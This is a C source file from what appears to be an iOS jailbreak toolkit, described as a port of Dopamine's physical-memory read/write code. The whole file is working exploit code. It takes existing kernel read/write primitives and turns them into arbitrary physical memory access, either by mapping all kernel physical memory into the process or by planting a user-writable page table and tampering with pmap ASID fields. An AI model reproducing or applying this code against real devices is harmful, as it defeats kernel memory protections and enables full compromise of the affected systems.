/*
 * SwordPhysRW.c - physical memory read/write backends.
 *
 * Faithful port of Dopamine's physrw.c and physrw_pte.c. Both backends
 * publish themselves through gPrimitives and, like Dopamine, NULL out
 * gPrimitives.kreadbuf/kwritebuf so every kernel access goes through the
 * physical backend from then on.
 */

#define _POSIX_C_SOURCE 199309L

#include "SwordPhysRW.h"
#include "SwordCore.h"
#include "SwordSupport.h"
#include "SwordKernel.h"
#include "SwordPTE.h"

#include <errno.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <pthread.h>
#include <unistd.h>
#include <time.h>
#if defined(__APPLE__)
#include <sys/sysctl.h>
#endif

#if defined(__aarch64__)
#define SWORD_DMB() asm volatile("dmb sy")
#else
#define SWORD_DMB()
#endif

#if defined(__APPLE__)
#define SWORD_USLEEP(us) usleep(us)
#else
static void sword_usleep_host(long us)
{
    struct timespec ts = { us / 1000000, (us % 1000000) * 1000 };
    nanosleep(&ts, NULL);
}
#define SWORD_USLEEP(us) sword_usleep_host(us)
#endif

#define PPLRW_USER_MAPPING_OFFSET_16K (0x1000000000ULL * 8) - 0x3000000000ULL
#define PPLRW_USER_MAPPING_OFFSET_4K  (0x40000000ULL * 256) - 0x3000000000ULL

static uint64_t sword_physrw_user_mapping_offset(void)
{
    return sword_pte_real_page_size() == 0x4000 ? PPLRW_USER_MAPPING_OFFSET_16K
                                                : PPLRW_USER_MAPPING_OFFSET_4K;
}

static uint64_t sword_physrw_magic_pt_address(void)
{
    return sword_pte_l1_block_size() * (sword_pte_l1_block_count() - 3);
}

/* Test seams (default: the real device addresses). */
static uint64_t g_user_mapping_offset = 0;
static uint64_t g_magic_pt_base = 0;

void sword_physrw_set_user_mapping_base(uint64_t base)
{
    g_user_mapping_offset = base;
}

void sword_physrw_pte_set_magic_pt_base(uint64_t base)
{
    g_magic_pt_base = base;
}

/* ===========================================================================
 * physrw.c - PPL-mapped whole physical space (A8 fallback)
 * ========================================================================= */

static uint64_t sword_physrw_phystouaddr(uint64_t pa)
{
    errno = 0;

    uint64_t physBase = kconstant(physBase);
    uint64_t physSize = kconstant(physSize);
    bool doBoundaryCheck = (physBase != 0 && physSize != 0);
    if (doBoundaryCheck) {
        if (pa < physBase || pa >= (physBase + physSize)) {
            errno = 1030;
            return 0;
        }
    }

    uint64_t mappingOffset = g_user_mapping_offset
        ? g_user_mapping_offset
        : sword_physrw_user_mapping_offset();
    uint64_t paUaStartOffset =
        physBase & ~(sword_pte_l1_block_mask() | (sword_pte_l1_block_mask() - 1));
    return (uint64_t)((pa - paUaStartOffset) + mappingOffset);
}

static uint64_t sword_physrw_kvtouaddr(uint64_t va)
{
    uint64_t pa = gPrimitives.vtophys
        ? gPrimitives.vtophys(kconstant(cpuTTEP), va)
        : sword_pte_vtophys(kconstant(cpuTTEP), va);
    if (!pa) {
        return 0;
    }
    return sword_physrw_phystouaddr(pa);
}

static int sword_physrw_physreadbuf(uint64_t pa, void *output, size_t size)
{
    uint64_t uaddr = sword_physrw_phystouaddr(pa);
    if (!uaddr && errno != 0) {
        memset(output, 0x0, size);
        return errno;
    }

    SWORD_DMB();
    memcpy(output, (void *)uaddr, size);
    return 0;
}

static int sword_physrw_physwritebuf(uint64_t pa, const void *input,
                                     size_t size)
{
    uint64_t uaddr = sword_physrw_phystouaddr(pa);
    if (!uaddr && errno != 0) {
        return errno;
    }

    memcpy((void *)uaddr, input, size);
    SWORD_DMB();
    return 0;
}

static int sword_physrw_physaccess_mapped(uint64_t pa, uint64_t size,
                                          void (*fn)(void *ptr))
{
    (void)size;
    uint64_t uaddr = sword_physrw_phystouaddr(pa);
    if (!uaddr) {
        return -1;
    }
    fn((void *)uaddr);
    return 0;
}

static int sword_physrw_handoff(int32_t pid)
{
    if (!pid) {
        return -1;
    }

    uint64_t proc = sword_proc_find(pid);
    if (!proc) {
        return -2;
    }

    int ret = 0;
    do {
        uint64_t task = sword_proc_task(proc);
        if (!task) { ret = -3; break; }

        uint64_t vmMap = kread_ptr(task + koffsetof(task, map));
        if (!vmMap) { ret = -4; break; }

        uint64_t pmap = kread_ptr(vmMap + koffsetof(vm_map, pmap));
        if (!pmap) { ret = -5; break; }

        /* iOS 26+ SPTM: physBase can be higher than what userspace L1 pages
         * can reflect; mask off the unreachable part of the address (the
         * same paUaStartOffset used by physrw_phystouaddr). */
        uint64_t paUaStartOffset =
            kconstant(physBase) &
            ~(sword_pte_l1_block_mask() | (sword_pte_l1_block_mask() - 1));

        uint64_t mappingOffset = g_user_mapping_offset
            ? g_user_mapping_offset
            : sword_physrw_user_mapping_offset();

        /* Map the entire kernel physical address space into userland,
         * starting at PPLRW_USER_MAPPING_OFFSET. */
        int mapInRet = sword_pte_pmap_map_in(
            pmap,
            kconstant(physBase) - paUaStartOffset + mappingOffset,
            kconstant(physBase), kconstant(physSize));
        if (mapInRet != 0) {
            ret = -10 + mapInRet;
        }
    } while (0);

    sword_proc_rele(proc);
    return ret;
}

int sword_physrw_init(bool received_handoff)
{
    int r = 0;
    if (!received_handoff) {
        r = sword_physrw_handoff((int32_t)getpid());
        if (r != 0) {
            return r;
        }
    }
    gPrimitives.physreadbuf = sword_physrw_physreadbuf;
    gPrimitives.physwritebuf = sword_physrw_physwritebuf;
    gPrimitives.physaccess_mapped = sword_physrw_physaccess_mapped;
    gPrimitives.kreadbuf = NULL;
    gPrimitives.kwritebuf = NULL;

    return r;
}

/* ===========================================================================
 * physrw_pte.c - magic page table backend (default on all non-A8)
 * ========================================================================= */
static uint64_t *gMagicPT = NULL;
static void *gAsid = NULL;
static pthread_mutex_t gLock;

static uint64_t sword_physrw_pte_magic_pt_base(void)
{
    return g_magic_pt_base ? g_magic_pt_base : sword_physrw_magic_pt_address();
}

static uint64_t sword_physrw_pte_page_mask(void)
{
    return sword_pte_real_page_size() - 1;
}

static void sword_physrw_pte_flush_tlb(void)
{
#if defined(__APPLE__)
    if (sword_support_darwin_at_least(27, 0, 0)) {
        /* TLB flush is unreliable on iOS 27; fall back to the slow way. */
        SWORD_USLEEP(80);
        SWORD_USLEEP(80);
        SWORD_DMB();
        return;
    }
#endif

    if (gAsid) {
        if (koffsetof(pmap, sw_asid)) {
            uint8_t *swAsid = (uint8_t *)gAsid;
            uint8_t fakeSwAsid = 0xFF;
            uint8_t origAsid = *swAsid;
            if (origAsid != fakeSwAsid) {
                *swAsid = fakeSwAsid;
                SWORD_DMB();
                SWORD_USLEEP(0); /* force context switch */
                *swAsid = origAsid;
                SWORD_DMB();
                return;
            }
        }
        else if (koffsetof(pmap, asid)) {
            uint16_t *asid = (uint16_t *)gAsid;
            uint16_t fakeAsid = 0xFFFF;
            uint16_t origAsid = *asid;
            if (origAsid != fakeAsid) {
                *asid = fakeAsid;
                SWORD_DMB();
                SWORD_USLEEP(0);
                *asid = origAsid;
                SWORD_DMB();
                return;
            }
        }
    }

    /* Fallback: gAsid NULL or already at the fake value. */
    SWORD_USLEEP(80);
    SWORD_USLEEP(80);
    SWORD_DMB();
}

static void sword_physrw_pte_acquire_window(uint64_t pa,
                                            void (*block)(void *ua, void *ctx),
                                            void *ctx)
{
    pthread_mutex_lock(&gLock);

    uint64_t *magicPT = gMagicPT;
    int toUse = 0;

    /* Find an existing entry for this physical page. */
    for (int i = 2; i < (int)sword_pte_l2_block_count(); i++) {
        if ((magicPT[i] & ARM_TTE_PA_MASK) == pa) {
            toUse = i;
            break;
        }
    }

    /* Otherwise find an empty slot. */
    if (toUse == 0) {
        for (int i = 2; i < (int)sword_pte_l2_block_count(); i++) {
            if (!magicPT[i]) {
                toUse = i;
                break;
            }
        }
    }

    /* Otherwise clear the whole table and take slot 2. */
    if (toUse == 0) {
        for (int i = 2; i < (int)sword_pte_l2_block_count(); i++) {
            magicPT[i] = 0;
        }
        sword_physrw_pte_flush_tlb();
        toUse = 2;
    }

    magicPT[toUse] = pa | PERM_TO_PTE(PERM_KRW_URW) | PTE_NON_GLOBAL |
                     PTE_OUTER_SHAREABLE | PTE_LEVEL3_ENTRY;
    SWORD_USLEEP(0);
    SWORD_DMB();
    SWORD_USLEEP(0);

    uint64_t ua = sword_physrw_pte_magic_pt_base() +
                  ((uint64_t)toUse * sword_pte_real_page_size());
    block((void *)ua, ctx);

    pthread_mutex_unlock(&gLock);
}

/* Per-chunk context for the page walk (Dopamine enumerate_pages split). */
struct sword_pte_chunk_io {
    uint64_t startPA;   /* first PA of the whole access */
    uint64_t curStart;  /* current chunk start (page-aligned or first chunk) */
    void *buf;          /* output (read) or input (write) */
    size_t size;        /* chunk size */
    int is_write;
};

static void sword_pte_chunk_copy(void *ua, void *ctxp)
{
    struct sword_pte_chunk_io *io = ctxp;
    uint64_t pageMask = sword_physrw_pte_page_mask();
    void *curUA = (uint8_t *)ua + (io->curStart & pageMask);
    if (io->is_write) {
        memcpy(curUA, (const uint8_t *)io->buf + (io->curStart - io->startPA),
               io->size);
    }
    else {
        memcpy((uint8_t *)io->buf + (io->curStart - io->startPA), curUA,
               io->size);
    }
    SWORD_DMB();
}

static int sword_physrw_pte_physreadbuf(uint64_t pa, void *output, size_t size)
{
    uint64_t pageMask = sword_physrw_pte_page_mask();
    uint64_t pageSize = sword_pte_real_page_size();

    uint64_t curStart = pa;
    size_t sizeLeft = size;
    while (sizeLeft > 0) {
        uint64_t pageOffset = curStart & pageMask;
        size_t curSize = sizeLeft;
        if (curSize > (size_t)(pageSize - pageOffset)) {
            curSize = (size_t)(pageSize - pageOffset);
        }

        struct sword_pte_chunk_io io = {
            pa, curStart, output, curSize, 0,
        };
        sword_physrw_pte_acquire_window(curStart & ~pageMask,
                                        sword_pte_chunk_copy, &io);

        curStart += curSize;
        sizeLeft -= curSize;
    }
    return 0;
}

static int sword_physrw_pte_physwritebuf(uint64_t pa, const void *input,
                                         size_t size)
{
    uint64_t pageMask = sword_physrw_pte_page_mask();
    uint64_t pageSize = sword_pte_real_page_size();

    uint64_t curStart = pa;
    size_t sizeLeft = size;
    while (sizeLeft > 0) {
        uint64_t pageOffset = curStart & pageMask;
        size_t curSize = sizeLeft;
        if (curSize > (size_t)(pageSize - pageOffset)) {
            curSize = (size_t)(pageSize - pageOffset);
        }

        struct sword_pte_chunk_io io = {
            pa, curStart, (void *)input, curSize, 1,
        };
        sword_physrw_pte_acquire_window(curStart & ~pageMask,
                                        sword_pte_chunk_copy, &io);

        curStart += curSize;
        sizeLeft -= curSize;
    }
    return 0;
}

struct sword_pte_access_io {
    uint64_t pa;
    void (*fn)(void *ptr);
};

static void sword_pte_access_run(void *ua, void *ctxp)
{
    struct sword_pte_access_io *io = ctxp;
    io->fn((void *)((uintptr_t)ua + (io->pa & sword_physrw_pte_page_mask())));
}

static int sword_physrw_pte_physaccess_mapped(uint64_t pa, uint64_t size,
                                              void (*fn)(void *ptr))
{
    uint64_t pageMask = sword_physrw_pte_page_mask();

    /* Access must not cross a page boundary. */
    if ((pa & ~pageMask) !=
        ((pa + ((size != 0) ? (size - 1) : size)) & ~pageMask)) {
        return -1;
    }

    struct sword_pte_access_io io = { pa, fn };

    sword_physrw_pte_acquire_window(pa & ~pageMask,
                                    sword_pte_access_run, &io);
    return 0;
}

static int sword_physrw_pte_handoff(uint64_t task, uint64_t *asidPtr)
{
    /*
     * task is resolved without any kernel symbol: sword_physrw_pte_init
     * obtains it via sword_task_self_via_port(), which walks the Mach task
     * port. This bypasses the allproc symbol lookup, which returns 0 on
     * iOS 16.7 because the kernel symtab is unmapped. Returning -2 here
     * used to mean "proc not found"; now it means "task not resolved".
     */
    if (!task) {
        return -2;
    }

    int ret = 0;
    do {

        uint64_t vmMap = kread_ptr(task + koffsetof(task, map));
        if (!vmMap) { ret = -4; break; }

        uint64_t pmap = kread_ptr(vmMap + koffsetof(vm_map, pmap));
        if (!pmap) { ret = -5; break; }

        uint64_t ttep = kread64(pmap + koffsetof(pmap, ttep));

        /* Allocate the magic page table at the last possible location. */
        int exp_r = sword_pte_pmap_expand_range(
            pmap, sword_physrw_pte_magic_pt_base(),
            sword_pte_l2_block_size());
        if (exp_r != 0) { ret = -6; break; }

        /* Map the magic page table in at MAGIC_PT_ADDRESS. */
        uint64_t leafLevel = PMAP_TT_L2_LEVEL;
        uint64_t magicPT = sword_pte_vtophys_lvl(ttep,
                                                  sword_physrw_pte_magic_pt_base(),
                                                  &leafLevel, NULL);
        if (!magicPT) { ret = -7; break; }
        physwrite64(magicPT,
                    magicPT | PERM_TO_PTE(PERM_KRW_URW) | PTE_NON_GLOBAL |
                        PTE_OUTER_SHAREABLE | PTE_LEVEL3_ENTRY);

        /* Map the pmap's asid field page right after the magic PT. */
        uint64_t asidOff = koffsetof(pmap, sw_asid) ? koffsetof(pmap, sw_asid) : koffsetof(pmap, asid);
        uint64_t asid = pmap + asidOff;
        uint64_t asid_page = asid & ~sword_physrw_pte_page_mask();
        uint64_t asid_page_pa = sword_pte_kvtophys(asid_page);
        uint64_t asid_pageoff = asid & sword_physrw_pte_page_mask();
        *asidPtr = sword_physrw_pte_magic_pt_base() +
                   sword_pte_real_page_size() + asid_pageoff;
        physwrite64(magicPT + 8,
                    asid_page_pa | PERM_TO_PTE(PERM_KRW_URW) |
                        PTE_NON_GLOBAL | PTE_OUTER_SHAREABLE |
                        PTE_LEVEL3_ENTRY);

        // task is our own, so the TLB flush always applies.
        sword_physrw_pte_flush_tlb();
    } while (0);

    return ret;
}

int sword_physrw_pte_init(bool received_handoff, uint64_t asid_ptr)
{
    if (pthread_mutex_init(&gLock, NULL) != 0) {
        return -8;
    }

    gMagicPT = (uint64_t *)sword_physrw_pte_magic_pt_base();

    if (!received_handoff) {
        uint64_t asid = 0;
        // Resolve the kernel task address without any symbol: the Mach task
        // port walk (sword_task_self_via_port) replaces the allproc-based
        // proc_find, which fails on iOS 16.7 where the symtab is unmapped.
        uint64_t task = sword_task_self_via_port();
        fprintf(stderr, "[sword] physrw_pte_init: task=%#llx\n",
                (unsigned long long)task);
        int r = sword_physrw_pte_handoff(task, &asid);
        fprintf(stderr, "[sword] physrw_pte_init: handoff=%d\n", r);
        if (r != 0) {
            return r;
        }
        gAsid = (void *)asid;
    }
    else {
        gAsid = (void *)asid_ptr;
    }

    gPrimitives.physreadbuf = sword_physrw_pte_physreadbuf;
    gPrimitives.physwritebuf = sword_physrw_pte_physwritebuf;
    gPrimitives.physaccess_mapped = sword_physrw_pte_physaccess_mapped;
    gPrimitives.kreadbuf = NULL;
    gPrimitives.kwritebuf = NULL;

    return 0;
}

bool sword_device_supports_physrw_pte(void)
{
#if defined(__APPLE__)
    uint32_t cpuFamily = 0;
    size_t len = sizeof(cpuFamily);
    sysctlbyname("hw.cpufamily", &cpuFamily, &len, NULL, 0);
    /* CPUFAMILY_ARM_TYPHOON (A8): physrw_pte causes unexplained watchdog
     * resets there, so the PPL-mapped physrw backend must be used instead. */
    if (cpuFamily == 0x0000000d) {
        return false;
    }
#endif
    return true;
}
